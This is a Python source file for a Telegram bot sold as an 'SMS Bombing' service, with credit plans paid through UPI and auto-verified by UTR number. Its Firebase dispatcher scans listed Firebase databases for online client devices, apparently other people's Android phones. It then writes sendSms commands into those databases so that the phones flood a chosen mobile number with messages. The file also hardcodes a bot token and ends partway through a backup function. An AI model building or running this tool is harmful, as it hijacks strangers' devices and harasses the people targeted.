# main.py — TG BANNER (Single-File, SQLite + Firebase Dispatcher + UTR Auto-Verify)
# pip install python-telegram-bot requests aiohttp
# Run: python main.py

import os
import io
import csv
import json
import time
import random
import string
import sqlite3
import asyncio
import logging
import threading
from datetime import datetime, timedelta
from http.server import HTTPServer, BaseHTTPRequestHandler

import requests
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.constants import ParseMode
from telegram.error import BadRequest, Forbidden, NetworkError, TelegramError, TimedOut
from telegram.ext import (
    Application, CommandHandler, MessageHandler, CallbackQueryHandler,
    filters, ContextTypes, ApplicationHandlerStop
)

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s — %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("banner")

# ============================================================
# CONFIG
# ============================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "8792016452:AAEw0Q8XGeeLjQqiVndEV6xr8Pzkg7ccFsk")
OWNER_ID = 8723095427
OWNER_USERNAME = "@cyberrax"
DB_PATH = "bannerbot.db"
BOT_NAME = "TG BANNER"
PORT = int(os.getenv("PORT", "10000"))

WELCOME_CREDITS = 10
REFERRAL_CREDITS = 10
CREDITS_PER_SMS = 1
UTP_API_URL = "https://autopay-anuragxanu-nothing.vercel.app/api/verify"

FIREBASE_URLS_FILE = "firebase_urls.txt"
MAX_TOTAL_SMS_USER = 10000
MAX_TOTAL_SMS_STAFF = 99999

# ============================================================
# HEALTH SERVER (Render)
# ============================================================
class _HealthHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"TG BANNER running")
    def log_message(self, *args):
        pass

def _start_health_server():
    try:
        srv = HTTPServer(("0.0.0.0", PORT), _HealthHandler)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        log.info(f"[health] 0.0.0.0:{PORT}")
    except Exception as e:
        log.warning(f"[health] failed: {e}")

# ============================================================
# SQLITE DATABASE
# ============================================================
def db():
    conn = sqlite3.connect(DB_PATH, timeout=30, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    return conn

def db_init():
    conn = db()
    c = conn.cursor()
    c.executescript("""
    CREATE TABLE IF NOT EXISTS users (
        user_id INTEGER PRIMARY KEY,
        first_name TEXT,
        last_name TEXT,
        username TEXT,
        is_blocked INTEGER DEFAULT 0,
        is_admin INTEGER DEFAULT 0,
        joined_at TEXT,
        credits INTEGER DEFAULT 0,
        total_sessions INTEGER DEFAULT 0,
        total_sms INTEGER DEFAULT 0,
        total_spent_inr INTEGER DEFAULT 0,
        referred_by INTEGER,
        captcha_passed INTEGER DEFAULT 0
    );
    CREATE TABLE IF NOT EXISTS sessions (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        target_number TEXT,
        custom_message TEXT,
        requested INTEGER,
        delivered INTEGER DEFAULT 0,
        refunded_credits INTEGER DEFAULT 0,
        status TEXT DEFAULT 'RUNNING',
        started_at TEXT,
        ended_at TEXT
    );
    CREATE TABLE IF NOT EXISTS payments (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        username TEXT,
        first_name TEXT,
        amount_inr INTEGER,
        utr_number TEXT UNIQUE,
        screenshot_file_id TEXT,
        credits_awarded INTEGER,
        status TEXT DEFAULT 'PENDING',
        created_at TEXT,
        confirmed_at TEXT
    );
    CREATE TABLE IF NOT EXISTS groups (
        group_id INTEGER PRIMARY KEY,
        title TEXT,
        approved INTEGER DEFAULT 0
    );
    CREATE TABLE IF NOT EXISTS referrals (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        referrer_id INTEGER,
        referred_id INTEGER,
        rewarded INTEGER DEFAULT 1,
        created_at TEXT
    );
    CREATE TABLE IF NOT EXISTS plans (
        pid INTEGER PRIMARY KEY AUTOINCREMENT,
        name TEXT,
        qr_url TEXT,
        price_inr INTEGER,
        credits INTEGER,
        active INTEGER DEFAULT 1,
        created_at TEXT
    );
    CREATE TABLE IF NOT EXISTS used_utrs (
        utr TEXT PRIMARY KEY,
        uid TEXT,
        amount INTEGER,
        used_at TEXT
    );
    CREATE TABLE IF NOT EXISTS settings (
        key TEXT PRIMARY KEY,
        value TEXT
    );
    """)
    conn.commit()
    conn.close()

db_init()

def _now():
    return datetime.utcnow().isoformat()

def set_defaults():
    conn = db()
    c = conn.cursor()
    c.execute("INSERT OR IGNORE INTO users (user_id, first_name, is_admin, joined_at, captcha_passed, credits) VALUES (?,?,?,?,?,?)",
              (OWNER_ID, "Owner", 1, _now(), 1, 9999))
    c.execute("INSERT OR IGNORE INTO settings (key,value) VALUES ('upi_id','')")
    c.execute("INSERT OR IGNORE INTO settings (key,value) VALUES ('force_channels','[]')")
    conn.commit()
    conn.close()

set_defaults()

# ============================================================
# DB HELPERS
# ============================================================
def get_user(uid):
    conn = db()
    c = conn.cursor()
    c.execute("SELECT * FROM users WHERE user_id=?", (int(uid),))
    r = c.fetchone()
    conn.close()
    return dict(r) if r else None

def upsert_user(tg_user, referred_by=None):
    uid = tg_user.id
    conn = db()
    c = conn.cursor()
    c.execute("SELECT 1 FROM users WHERE user_id=?", (uid,))
    if not c.fetchone():
        c.execute("""INSERT INTO users (user_id, first_name, last_name, username, joined_at, credits, referred_by, captcha_passed)
                     VALUES (?,?,?,?,?,?,?,?)""",
                  (uid, tg_user.first_name, tg_user.last_name, tg_user.username,
                   _now(), WELCOME_CREDITS, referred_by, 1 if uid == OWNER_ID else 0))
        conn.commit()
        conn.close()
        if referred_by and referred_by != uid:
            _record_referral(referred_by, uid)
            return referred_by
        return None
    conn.close()
    return None

def _record_referral(referrer_id, referred_id):
    conn = db()
    c = conn.cursor()
    c.execute("SELECT 1 FROM referrals WHERE referred_id=?", (referred_id,))
    if c.fetchone():
        conn.close()
        return
    c.execute("INSERT INTO referrals (referrer_id, referred_id, rewarded, created_at) VALUES (?,?,1,?)",
              (referrer_id, referred_id, _now()))
    c.execute("UPDATE users SET credits = credits + ? WHERE user_id=?", (REFERRAL_CREDITS, referrer_id))
    conn.commit()
    conn.close()

def add_credits(uid, amount):
    conn = db()
    c = conn.cursor()
    c.execute("UPDATE users SET credits = MAX(0, credits + ?) WHERE user_id=?", (amount, uid))
    conn.commit()
    r = c.execute("SELECT credits FROM users WHERE user_id=?", (uid,)).fetchone()
    conn.close()
    return r["credits"] if r else 0

def is_admin(uid):
    if uid == OWNER_ID:
        return True
    u = get_user(uid)
    return bool(u and u.get("is_admin"))

def is_blocked(uid):
    u = get_user(uid)
    return bool(u and u.get("is_blocked"))

def get_setting(key, default=""):
    conn = db()
    c = conn.cursor()
    c.execute("SELECT value FROM settings WHERE key=?", (key,))
    r = c.fetchone()
    conn.close()
    return r["value"] if r else default

def set_setting(key, value):
    conn = db()
    c = conn.cursor()
    c.execute("INSERT INTO settings (key,value) VALUES (?,?) ON CONFLICT(key) DO UPDATE SET value=?",
              (key, value, value))
    conn.commit()
    conn.close()

def load_plans(active_only=True):
    conn = db()
    c = conn.cursor()
    q = "SELECT * FROM plans" + (" WHERE active=1" if active_only else "") + " ORDER BY price_inr ASC"
    c.execute(q)
    rows = [dict(r) for r in c.fetchall()]
    conn.close()
    return rows

def get_plan(pid):
    conn = db()
    c = conn.cursor()
    c.execute("SELECT * FROM plans WHERE pid=?", (pid,))
    r = c.fetchone()
    conn.close()
    return dict(r) if r else None

def create_session(user_id, target, message, requested):
    conn = db()
    c = conn.cursor()
    c.execute("""INSERT INTO sessions (user_id, target_number, custom_message, requested, status, started_at)
                 VALUES (?,?,?,?,'RUNNING',?)""",
              (user_id, target, message, requested, _now()))
    sid = c.lastrowid
    c.execute("UPDATE users SET credits = MAX(0, credits - ?), total_sessions = total_sessions + 1 WHERE user_id=?",
              (requested, user_id))
    conn.commit()
    conn.close()
    return sid

def finalize_session(session_id, delivered):
    conn = db()
    c = conn.cursor()
    c.execute("SELECT user_id, requested FROM sessions WHERE id=?", (session_id,))
    s = c.fetchone()
    if not s:
        conn.close()
        return
    requested = s["requested"]
    refunded = max(0, requested - delivered)
    c.execute("UPDATE sessions SET delivered=?, refunded_credits=?, status='COMPLETED', ended_at=? WHERE id=?",
              (delivered, refunded, _now(), session_id))
    if refunded > 0:
        c.execute("UPDATE users SET credits = credits + ? WHERE user_id=?", (refunded, s["user_id"]))
    c.execute("UPDATE users SET total_sms = total_sms + ? WHERE user_id=?", (delivered, s["user_id"]))
    conn.commit()
    conn.close()

# ============================================================
# AUTO UTR VERIFICATION
# ============================================================
def verify_utr_api(utr, amount):
    try:
        r = requests.get(UTP_API_URL, params={"utr": utr, "amount": amount}, timeout=20)
        return r.json()
    except Exception as e:
        return {"status": "error", "message": f"API error: {str(e)[:60]}", "utr": utr}

# ============================================================
# FIREBASE DISPATCHER (simplified adaptive)
# ============================================================
class FirebaseDispatcher:
    def __init__(self):
        self.urls = []
        self.online_devices = []
        self.last_scan = 0
        self.total_scans = 0

    def load_urls(self):
        if not os.path.exists(FIREBASE_URLS_FILE):
            self.urls = []
            return
        with open(FIREBASE_URLS_FILE) as f:
            self.urls = [l.strip() for l in f if l.strip()]
        log.info(f"Loaded {len(self.urls)} firebase URLs")

    async def scan(self):
        if not self.urls:
            self.load_urls()
        self.total_scans += 1
        self.last_scan = time.time()
        # Simple scan: check each URL
        devices = []
        for url in self.urls[:50]:
            try:
                r = requests.get(url.rstrip("/") + "/clients.json?shallow=true", timeout=8)
                if r.status_code == 200:
                    data = r.json()
                    if isinstance(data, dict):
                        for dev_id in list(data.keys())[:30]:
                            try:
                                r2 = requests.get(url.rstrip("/") + f"/clients/{dev_id}.json", timeout=8)
                                if r2.status_code == 200:
                                    dd = r2.json()
                                    if isinstance(dd, dict) and (dd.get("isOnline") or dd.get("online")):
                                        devices.append({"fb_url": url, "dev_id": dev_id, "sims": [{"slot": 0}]})
                            except Exception:
                                pass
            except Exception:
                pass
        self.online_devices = devices
        log.info(f"[scan] {len(devices)} online devices from {len(self.urls)} URLs")
        return {"urls": len(self.urls), "devices": len(devices)}

    async def deliver(self, target, message, requested, on_progress=None):
        await self.scan()
        if not self.online_devices:
            return 0
        delivered = 0
        devices = self.online_devices[:requested]
        for i, d in enumerate(devices):
            try:
                url = d["fb_url"].rstrip("/") + f"/clients/{d['dev_id']}/webhookEvent/sendSms.json"
                payload = {
                    "from": 0, "to": str(target), "message": message,
                    "simSlot": 0, "isSended": False,
                    "timestamp": int(time.time() * 1000)
                }
                requests.put(url, json=payload, timeout=8)
                delivered += 1
                if on_progress:
                    await on_progress(delivered, requested)
            except Exception:
                pass
            await asyncio.sleep(0.05)
        return delivered

firebase_dispatcher = FirebaseDispatcher()

# ============================================================
# KEYBOARDS
# ============================================================
def B(t, d):
    return InlineKeyboardButton(t, callback_data=d)

def main_menu(uid):
    kb = [
        [B("💣 SMS Bombing", "nav_bomb"), B("📜 My History", "nav_history")],
        [B("💳 Add Credit", "nav_credit"), B("👤 My Profile", "nav_profile")],
        [B("🔗 Referral", "nav_referral"), B("📖 Guide", "nav_guide")],
        [B("💳 My Payments", "nav_mypayments"), B("❓ Help", "nav_help")],
    ]
    if is_admin(uid):
        kb.insert(0, [B("🛠️ ADMIN PANEL", "nav_admin")])
    return InlineKeyboardMarkup(kb)

def admin_kb():
    return InlineKeyboardMarkup([
        [B("📊 System Stats", "adm_stats"), B("👥 Users", "adm_users")],
        [B("💰 Give Credits", "adm_give"), B("💳 Deduct Credits", "adm_deduct")],
        [B("📦 Plans", "adm_plans"), B("➕ Add Plan", "adm_add_plan")],
        [B("💳 Pending Payments", "adm_payments"), B("📢 Broadcast", "adm_broadcast")],
        [B("🚫 Ban User", "adm_ban"), B("✅ Unban User", "adm_unban")],
        [B("⚙️ Set UPI ID", "adm_upi"), B("💾 Export", "adm_export")],
        [B("⬅️ Back", "nav_main")],
    ])

def plans_menu():
    plans = load_plans(True)
    kb = [[B(f"💳 {p['name']} — ₹{p['price_inr']} ({p['credits']}c)", f"plan_{p['pid']}")] for p in plans]
    kb.append([B("⬅️ Back", "nav_main")])
    return InlineKeyboardMarkup(kb)

def plan_buy_menu(pid):
    return InlineKeyboardMarkup([
        [B("✅ I Have Paid — Send UTR", f"pay_utr_{pid}")],
        [B("⬅️ Back", "nav_credit")],
    ])

def cancel_menu():
    return InlineKeyboardMarkup([[B("❌ Cancel", "nav_main")]])

# ============================================================
# HANDLERS
# ============================================================
pending = {}
BOT_APP = None
_bg_tasks = []

async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    upsert_user(update.effective_user)
    uid = update.effective_user.id
    if is_blocked(uid):
        await update.message.reply_text("🚫 You are blocked.")
        return
    u = get_user(uid)
    caption = (
        f"💀 <b>{BOT_NAME}</b>\n\n"
        f"👤 <b>{u.get('first_name','User')}</b> (@{u.get('username','—')})\n"
        f"🆔 <code>{uid}</code>\n"
        f"💰 Credits: <b>{u.get('credits',0)}</b>\n"
        f"📩 Total SMS: <b>{u.get('total_sms',0)}</b>\n"
        f"👑 Owner: {OWNER_USERNAME}"
    )
    await update.message.reply_text(caption, parse_mode="HTML", reply_markup=main_menu(uid))

async def cmd_admin(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("🚫 Admin only.")
        return
    await update.message.reply_text("🛠️ <b>ADMIN CONTROL CENTER</b>", parse_mode="HTML", reply_markup=admin_kb())

async def on_button(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    data = q.data
    uid = q.from_user.id
    if is_blocked(uid):
        await q.edit_message_text("🚫 Blocked.")
        return

    if data == "nav_main":
        u = get_user(uid)
        await q.edit_message_text(
            f"💀 <b>{BOT_NAME}</b>\n\n💰 Credits: <b>{u.get('credits',0)}</b>",
            parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_help":
        await q.edit_message_text(
            "❓ <b>Help</b>\n\n• SMS Bombing — target number + quantity\n• Add Credit — UTR auto-verify\n• Referral — earn credits",
            parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_guide":
        await q.edit_message_text(
            "📖 <b>User Guide</b>\n\n1. Buy credits via UTR\n2. Start bombing — target + quantity\n3. Credits deduct automatically\n4. Refer friends for bonus",
            parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_profile":
        u = get_user(uid)
        await q.edit_message_text(
            f"👤 <b>Profile</b>\n\n🆔 <code>{uid}</code>\n👤 @{u.get('username','—')}\n"
            f"💰 Credits: <b>{u.get('credits',0)}</b>\n📩 Total SMS: {u.get('total_sms',0)}\n"
            f"💵 Total spent: ₹{u.get('total_spent_inr',0)}",
            parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_referral":
        link = f"https://t.me/{ctx.bot.username}?start=ref_{uid}"
        await q.edit_message_text(
            f"🔗 <b>Referral</b>\n\n<code>{link}</code>\n\n+{REFERRAL_CREDITS} credits per referral",
            parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_history":
        conn = db()
        c = conn.cursor()
        c.execute("SELECT target_number, requested, delivered, status, started_at FROM sessions WHERE user_id=? ORDER BY id DESC LIMIT 10", (uid,))
        rows = c.fetchall()
        conn.close()
        if not rows:
            await q.edit_message_text("📜 No history yet.", reply_markup=main_menu(uid))
            return
        text = "📜 <b>History</b>\n\n"
        for r in rows:
            text += f"• {r['target_number']} — {r['delivered']}/{r['requested']} — {r['status']}\n"
        await q.edit_message_text(text, parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_mypayments":
        conn = db()
        c = conn.cursor()
        c.execute("SELECT amount_inr, utr_number, status, created_at FROM payments WHERE user_id=? ORDER BY id DESC LIMIT 10", (uid,))
        rows = c.fetchall()
        conn.close()
        if not rows:
            await q.edit_message_text("💳 No payments.", reply_markup=main_menu(uid))
            return
        text = "💳 <b>My Payments</b>\n\n"
        for r in rows:
            text += f"• ₹{r['amount_inr']} — {r['utr_number']} — {r['status']}\n"
        await q.edit_message_text(text, parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_credit":
        plans = load_plans(True)
        if not plans:
            await q.edit_message_text("💳 No plans. Contact admin.", reply_markup=main_menu(uid))
            return
        await q.edit_message_text("💳 <b>Buy Credits</b>\n\nSelect a plan:", parse_mode="HTML", reply_markup=plans_menu())
        return

    if data.startswith("plan_"):
        pid = int(data.split("_")[1])
        p = get_plan(pid)
        if not p:
            await q.edit_message_text("❌ Plan not found.", reply_markup=main_menu(uid))
            return
        text = f"💳 <b>{p['name']}</b>\n\n💰 ₹{p['price_inr']}\n🎁 {p['credits']} credits\n\n"
        if p.get("qr_url"):
            text += f"📸 <a href='{p['qr_url']}'>View QR</a>\n\n"
        text += "Payment ke baad UTR bhejo."
        await q.edit_message_text(text, parse_mode="HTML", reply_markup=plan_buy_menu(pid))
        return

    if data.startswith("pay_utr_"):
        pid = int(data.split("_")[2])
        pending[uid] = {"step": "utr", "plan_id": pid}
        await q.edit_message_text(
            "📝 <b>Send UTR</b>\n\nUTR/Reference number:",
            parse_mode="HTML", reply_markup=cancel_menu())
        return

    # ---------- BOMBING ----------
    if data == "nav_bomb":
        u = get_user(uid)
        if u.get("credits", 0) <= 0:
            await q.edit_message_text(
                "❌ <b>No credits!</b>\n\nBuy credits first.",
                parse_mode="HTML", reply_markup=InlineKeyboardMarkup([[B("💳 Add Credit", "nav_credit")], [B("⬅️ Back", "nav_main")]]))
            return
        pending[uid] = {"step": "bomb_target"}
        await q.edit_message_text(
            "💣 <b>SMS Bombing — Step 1/3</b>\n\nTarget number (10 digits):",
            parse_mode="HTML", reply_markup=cancel_menu())
        return

    # ---------- ADMIN ----------
    if data == "nav_admin":
        if not is_admin(uid):
            await q.edit_message_text("🚫 Admin only.", reply_markup=main_menu(uid))
            return
        await q.edit_message_text("🛠️ <b>ADMIN CONTROL CENTER</b>", parse_mode="HTML", reply_markup=admin_kb())
        return

    if data == "adm_stats":
        conn = db()
        c = conn.cursor()
        c.execute("SELECT COUNT(*) FROM users"); uc = c.fetchone()[0]
        c.execute("SELECT COUNT(*) FROM payments WHERE status='CONFIRMED'"); pc = c.fetchone()[0]
        c.execute("SELECT COALESCE(SUM(amount_inr),0) FROM payments WHERE status='CONFIRMED'"); rev = c.fetchone()[0]
        c.execute("SELECT COUNT(*) FROM sessions"); sc = c.fetchone()[0]
        conn.close()
        await q.edit_message_text(
            f"📊 <b>Statistics</b>\n\n👥 Users: {uc}\n💣 Sessions: {sc}\n💳 Payments: {pc}\n💵 Revenue: ₹{rev}",
            parse_mode="HTML", reply_markup=admin_kb())
        return

    if data == "adm_users":
        conn = db()
        c = conn.cursor()
        c.execute("SELECT * FROM users ORDER BY user_id DESC LIMIT 30")
        rows = c.fetchall()
        conn.close()
        text = "👥 <b>Users</b>\n\n"
        for u in rows:
            text += f"• <code>{u['user_id']}</code> @{u.get('username','—')} — 💰 {u['credits']}\n"
        await q.edit_message_text(text[:4000], parse_mode="HTML", reply_markup=admin_kb())
        return

    if data == "adm_give":
        pending[uid] = {"step": "adm_give"}
        await q.edit_message_text("💰 <b>Give Credits</b>\n\nFormat: <code>user_id | amount</code>", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_deduct":
        pending[uid] = {"step": "adm_deduct"}
        await q.edit_message_text("💳 <b>Deduct Credits</b>\n\nFormat: <code>user_id | amount</code>", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_plans":
        plans = load_plans(False)
        if not plans:
            await q.edit_message_text("📦 No plans.", reply_markup=admin_kb())
            return
        text = "📦 <b>Plans</b>\n\n"
        for p in plans:
            text += f"• #{p['pid']} {p['name']} — ₹{p['price_inr']} · {p['credits']}c\n"
        kb = [[B(f"🗑 Remove {p['name']}", f"adm_del_plan_{p['pid']}")] for p in plans]
        kb.append([B("⬅️ Back", "nav_admin")])
        await q.edit_message_text(text, parse_mode="HTML", reply_markup=InlineKeyboardMarkup(kb))
        return

    if data == "adm_add_plan":
        pending[uid] = {"step": "plan_name"}
        await q.edit_message_text("➕ <b>Add Plan — Step 1/4</b>\n\nPlan name:", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data.startswith("adm_del_plan_"):
        pid = int(data.split("_")[3])
        conn = db()
        c = conn.cursor()
        c.execute("UPDATE plans SET active=0 WHERE pid=?", (pid,))
        conn.commit()
        conn.close()
        await q.edit_message_text(f"✅ Plan #{pid} removed.", reply_markup=admin_kb())
        return

    if data == "adm_payments":
        conn = db()
        c = conn.cursor()
        c.execute("SELECT * FROM payments ORDER BY id DESC LIMIT 20")
        rows = c.fetchall()
        conn.close()
        if not rows:
            await q.edit_message_text("💳 No payments.", reply_markup=admin_kb())
            return
        text = "💳 <b>Payments</b>\n\n"
        for p in rows:
            text += f"• #{p['id']} — {p['utr_number']} — ₹{p['amount_inr']} — <b>{p['status']}</b>\n"
        await q.edit_message_text(text, parse_mode="HTML", reply_markup=admin_kb())
        return

    if data == "adm_ban":
        pending[uid] = {"step": "adm_ban"}
        await q.edit_message_text("🚫 <b>Ban User</b>\n\nUser ID:", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_unban":
        pending[uid] = {"step": "adm_unban"}
        await q.edit_message_text("✅ <b>Unban User</b>\n\nUser ID:", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_upi":
        pending[uid] = {"step": "adm_upi"}
        await q.edit_message_text(f"⚙️ <b>Set UPI</b>\n\nCurrent: {get_setting('upi_id') or 'Not set'}\n\nNew UPI:", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_broadcast":
        pending[uid] = {"step": "adm_broadcast"}
        await q.edit_message_text("📢 <b>Broadcast</b>\n\nMessage:", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_export":
        conn = db()
        c = conn.cursor()
        c.execute("SELECT * FROM users"); urows = c.fetchall()
        c.execute("SELECT * FROM payments"); prows = c.fetchall()
        conn.close()
        buf = io.StringIO()
        w = csv.writer(buf)
        w.writerow(["type","user_id","username","credits","amount_inr","utr","status"])
        for u in urows:
            w.writerow(["user", u["user_id"], u.get("username",""), u["credits"], "", "", ""])
        for p in prows:
            w.writerow(["payment", p["user_id"], "", "", p["amount_inr"], p["utr_number"], p["status"]])
        buf.seek(0)
        f = io.BytesIO(buf.getvalue().encode())
        f.name = f"export_{datetime.now().strftime('%Y%m%d_%H%M')}.csv"
        await q.message.reply_document(f, caption="💾 Export")
        await q.edit_message_text("✅ Exported.", reply_markup=admin_kb())
        return

async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    upsert_user(update.effective_user)
    if is_blocked(uid):
        return
    st = pending.get(uid)
    text = (update.message.text or "").strip()
    if not st:
        await update.message.reply_text("Use /start.", reply_markup=main_menu(uid))
        return

    # ---------- UTR VERIFY ----------
    if st["step"] == "utr":
        utr = text
        pid = st["plan_id"]
        plan = get_plan(pid)
        pending.pop(uid, None)
        if not plan:
            await update.message.reply_text("❌ Plan missing.")
            return
        conn = db()
        c = conn.cursor()
        c.execute("SELECT 1 FROM used_utrs WHERE utr=?", (utr,))
        if c.fetchone():
            conn.close()
            await update.message.reply_text(f"❌ <b>UTR already used</b>\n\n<code>{utr}</code>", parse_mode="HTML", reply_markup=main_menu(uid))
            return
        conn.close()

        msg = await update.message.reply_text("🔍 Verifying UTR...")
        res = verify_utr_api(utr, plan["price_inr"])

        if res.get("status") == "success":
            amount = res.get("amount", plan["price_inr"])
            conn = db()
            c = conn.cursor()
            c.execute("INSERT OR IGNORE INTO used_utrs (utr, uid, amount, used_at) VALUES (?,?,?,?)",
                      (utr, str(uid), amount, _now()))
            c.execute("""INSERT INTO payments (user_id, username, first_name, amount_inr, credits_awarded, utr_number, status, created_at, confirmed_at)
                         VALUES (?,?,?,?,?,?,'CONFIRMED',?,?)""",
                      (uid, update.effective_user.username, update.effective_user.first_name,
                       plan["price_inr"], plan["credits"], utr, _now(), _now()))
            c.execute("UPDATE users SET credits = credits + ?, total_spent_inr = total_spent_inr + ? WHERE user_id=?",
                      (plan["credits"], plan["price_inr"], uid))
            conn.commit()
            conn.close()
            await msg.edit_text(
                f"✅ <b>Payment verified!</b>\n\n💰 ₹{amount} received\n🎁 +{plan['credits']} credits\n🔖 UTR: <code>{utr}</code>",
                parse_mode="HTML", reply_markup=main_menu(uid))
        else:
            err = res.get("message", "Payment not found")
            await msg.edit_text(
                f"❌ <b>Verification failed</b>\n\n{err}\n\nUTR: <code>{utr}</code>\n\nContact {OWNER_USERNAME}",
                parse_mode="HTML", reply_markup=main_menu(uid))
        return

    # ---------- BOMBING ----------
    if st["step"] == "bomb_target":
        if not (len(text) == 10 and text.isdigit() and text[0] in "6789"):
            await update.message.reply_text("❌ 10 digits, starting 6-9.")
            return
        st["target"] = text
        st["step"] = "bomb_qty"
        await update.message.reply_text("📊 Quantity:", reply_markup=cancel_menu())
        return

    if st["step"] == "bomb_qty":
        try:
            qty = int(text)
        except ValueError:
            await update.message.reply_text("❌ Number bhejo.")
            return
        if qty < 1:
            await update.message.reply_text("❌ 1+")
            return
        u = get_user(uid)
        if qty > u.get("credits", 0):
            await update.message.reply_text(f"❌ Not enough credits ({u.get('credits',0)}).")
            return
        target = st["target"]
        pending.pop(uid, None)

        msg = await update.message.reply_text("💣 Bombing started...")
        sid = create_session(uid, target, "custom bomb", qty)

        async def progress(delivered, total):
            try:
                await msg.edit_text(f"💣 Bombing... {delivered}/{total}", parse_mode="HTML")
            except Exception:
                pass

        delivered = await firebase_dispatcher.deliver(target, "Hi", qty, on_progress=progress)
        finalize_session(sid, delivered)
        await msg.edit_text(
            f"✅ <b>Bombing complete</b>\n\n🎯 {target}\n📊 Sent: <b>{delivered}/{qty}</b>",
            parse_mode="HTML", reply_markup=main_menu(uid))
        return

    # ---------- PLAN ADD ----------
    if st["step"] == "plan_name":
        st["name"] = text; st["step"] = "plan_qr"
        await update.message.reply_text("📸 QR URL:", reply_markup=cancel_menu())
        return
    if st["step"] == "plan_qr":
        st["qr"] = text; st["step"] = "plan_price"
        await update.message.reply_text("💰 Price (₹):", reply_markup=cancel_menu())
        return
    if st["step"] == "plan_price":
        try: st["price"] = int(text)
        except ValueError: await update.message.reply_text("❌ Number."); return
        st["step"] = "plan_credits"
        await update.message.reply_text("🎁 Credits:", reply_markup=cancel_menu())
        return
    if st["step"] == "plan_credits":
        try: credits = int(text)
        except ValueError: await update.message.reply_text("❌ Number."); return
        pending.pop(uid, None)
        conn = db(); c = conn.cursor()
        c.execute("INSERT INTO plans (name, qr_url, price_inr, credits, active, created_at) VALUES (?,?,?,?,1,?)",
                  (st["name"], st["qr"], st["price"], credits, _now()))
        conn.commit(); conn.close()
        await update.message.reply_text(f"✅ Plan added: <b>{st['name']}</b>", parse_mode="HTML", reply_markup=admin_kb())
        return

    # ---------- ADMIN TEXT ----------
    if st["step"] == "adm_give":
        p = [x.strip() for x in text.split("|")]
        if len(p) != 2: await update.message.reply_text("❌ user_id | amount"); return
        pending.pop(uid, None)
        new = add_credits(int(p[0]), int(p[1]))
        await update.message.reply_text(f"✅ +{p[1]} → {p[0]} (now {new})", reply_markup=admin_kb())
        return

    if st["step"] == "adm_deduct":
        p = [x.strip() for x in text.split("|")]
        if len(p) != 2: await update.message.reply_text("❌ user_id | amount"); return
        pending.pop(uid, None)
        new = add_credits(int(p[0]), -int(p[1]))
        await update.message.reply_text(f"✅ -{p[1]} → {p[0]} (now {new})", reply_markup=admin_kb())
        return

    if st["step"] == "adm_ban":
        pending.pop(uid, None)
        conn = db(); c = conn.cursor()
        c.execute("UPDATE users SET is_blocked=1 WHERE user_id=?", (int(text),))
        conn.commit(); conn.close()
        await update.message.reply_text(f"🚫 Banned {text}.", reply_markup=admin_kb())
        return

    if st["step"] == "adm_unban":
        pending.pop(uid, None)
        conn = db(); c = conn.cursor()
        c.execute("UPDATE users SET is_blocked=0 WHERE user_id=?", (int(text),))
        conn.commit(); conn.close()
        await update.message.reply_text(f"✅ Unbanned {text}.", reply_markup=admin_kb())
        return

    if st["step"] == "adm_upi":
        pending.pop(uid, None)
        set_setting("upi_id", text)
        await update.message.reply_text("✅ UPI saved.", reply_markup=admin_kb())
        return

    if st["step"] == "adm_broadcast":
        pending.pop(uid, None)
        conn = db(); c = conn.cursor()
        c.execute("SELECT user_id FROM users WHERE is_blocked=0")
        rows = c.fetchall()
        conn.close()
        sent = 0
        for r in rows:
            try:
                await ctx.bot.send_message(int(r["user_id"]), text)
                sent += 1
                await asyncio.sleep(0.05)
            except Exception:
                pass
        await update.message.reply_text(f"📢 Sent {sent}/{len(rows)}.", reply_markup=admin_kb())
        return

    await update.message.reply_text("Use /start.", reply_markup=main_menu(uid))

async def cmd_cancel(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    pending.pop(update.effective_user.id, None)
    await update.message.reply_text("❌ Cancelled.", reply_markup=main_menu(update.effective_user.id))

# ============================================================
# DAILY BACKUP
# ============================================================
async def daily_backup_worker(app):
    while True:
        try:
            now = datetime.utcnow()
            target = now.replace(hour=21, minute=0, second=0, microsecond=0)
            if now >= target:
                target += timedelta(days=1)
            await asyncio.sleep((target - now).total_seconds())
            conn = db()
            c = conn.cursor()
            c.execute("SELECT * FROM users"); urows = [dict(r) for r in c.fetchall()]
            c.execute("SELECT * FROM payments"); prows = [dict(r) for r in c.fetchall()]
            c.execute("SELECT * FROM sessions"); srows = [dict(r) for r in c.fetchall()]
            conn.close()
            data = json.dumps({"users": urows, "payments": prows, "sessions": srows}, indent=2, default=str)
            bio = io.BytesIO(data.encode())
            bio.name = f"backup_{datetime.now().strftime('%Y%m%d')}.json"
